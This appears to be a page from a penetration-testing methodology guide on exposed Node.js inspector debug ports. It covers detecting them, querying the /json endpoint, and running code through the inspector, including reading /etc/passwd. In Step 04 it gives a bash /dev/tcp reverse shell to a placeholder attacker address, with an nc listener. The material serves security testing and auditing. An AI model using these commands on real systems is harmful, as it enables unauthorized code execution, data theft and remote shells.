> **Purpose:** a debug port is an open door that the developer left for themselves. When a process starts with `--inspect`, `--debug`, or a similar flag, it usually accepts commands from anyone who can reach the port. These are not a protocol you scan for by name — you find them in a process list, a `netstat` output, or a container config, then talk to them directly.

## Detect a debug port

### Step 01 — Find the process and the port

**Priority:** Core · **Run on:** target · **Status:** Documented

```bash
ps aux | grep -- --inspect
ps aux | grep -- --debug
ss -tulpn
netstat -ano
```

**Look for:** a process started with `--inspect`, `--inspect-brk`, `--debug`, or `--debug-brk`, and the port it bound to (9229 is the Node default).
**Decision:** bound to `0.0.0.0` or the target's own address → reachable in Step 02. Bound to `127.0.0.1` → you need local access or a tunnel.
**Next:** Step 02.
**Common mistake:** reading only `ps aux` without the full command line. The flag is often at the end of a long `node` invocation.
**Evidence:** the process command line and the listening socket.

## Anonymous access

### Step 02 — Reach the inspector endpoint

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS http://<TARGET_IP>:9229/json
curl -sS http://<TARGET_IP>:9229/json/list
node inspect <TARGET_IP>:9229
```

**Look for:** a JSON array with a `webSocketDebuggerUrl`, or `Debugger attached` from the CLI.
**Decision:** the JSON responds → Step 03. Connection refused but the port is open → the inspector may speak only WebSocket; use the Node CLI or a DevTools tunnel.
**Next:** Step 03.
**Common mistake:** loading the port in a browser. The inspector protocol is WebSocket, not plain HTTP; the browser shows only the JSON metadata.
**Evidence:** the JSON metadata (with the URL) and the attached-debugger message.

## Exploit

### Step 03 — Execute in the target's context

**Priority:** Advanced · **Run on:** target · **Status:** Documented

**Prerequisites:** the inspector is reachable and `node inspect` has attached.

```text
exec('process.getuid()')
exec('require("child_process").execSync("id").toString()')
exec('require("child_process").execSync("cat /etc/passwd").toString()')
```

```bash
node inspect <TARGET_IP>:9229
```

**Look for:** the return value of each expression — the UID, the `id` output, or file contents.
**Decision:** execution works → the process's own privileges are your privileges. Drop to a shell in Step 04.
**Next:** Step 04.
**Common mistake:** assuming the inspector runs as root. It runs as the process owner; check `process.getuid()` before planning escalation.
**Evidence:** the expression and its output, plus the process owner.

### Step 04 — Turn the inspector into a shell

**Priority:** Advanced · **Run on:** target · **Status:** Documented

**Prerequisites:** code execution through the inspector from Step 03.

```text
exec('require("child_process").execSync("bash -i >& /dev/tcp/<ATTACKER_IP>/<LOCAL_PORT> 0>&1")')
```

```bash
nc -lvnp <LOCAL_PORT>
```

**Look for:** a callback on the listener with the target's hostname and `id`.
**Decision:** shell arrives → capture proof and enumerate locally. No callback → outbound egress is filtered; read files through `exec` instead.
**Next:** the Linux PrivEsc page.
**Common mistake:** sending a Bash payload to a process that is not Bash. Confirm the OS and shell first, or read the flag through `exec` and skip the shell.
**Evidence:** the callback, `id`, `hostname`, and the process command line that exposed the port.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| `--inspect` in a process list | Check the bind address (Step 01) | Assume it is local-only |
| Bound to `127.0.0.1` | Tunnel or get local access | Try to connect directly |
| `/json` responds | Attach with `node inspect` (Step 02) | Use a browser as the client |
| Execution works | Read files or spawn a shell (Steps 03-04) | Assume root |
| No egress | Read data through `exec` | Fight a filtered reverse shell |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `Connection refused` | Bound to loopback only | Tunnel to the port or run locally |
| `WebSocket connection failed` | Wrong client or URL | Use `node inspect` or the `ws://` URL from `/json` |
| `exec` returns undefined | Async context | Use `execSync(...).toString()` |
| Inspector closes immediately | `--inspect-brk` waits for a breakpoint | Resume or attach a DevTools client |

## Evidence

- The process command line showing the debug flag and the port.
- The `/json` metadata proving the inspector is open.
- The executed expressions and their output.
- The shell callback and `id`, if one was obtained.

## References

- Node.js inspector: <https://nodejs.org/en/docs/guides/debugging-getting-started/>
- `node inspect --help`.

## Verification note

The Node.js inspector technique is carried over from the previous `other-services` page and reworded. `node` is installed on the audit host but no inspector was contacted, so every step is **Documented**. Remote bind addresses are environment dependent, and the shell step needs outbound egress.
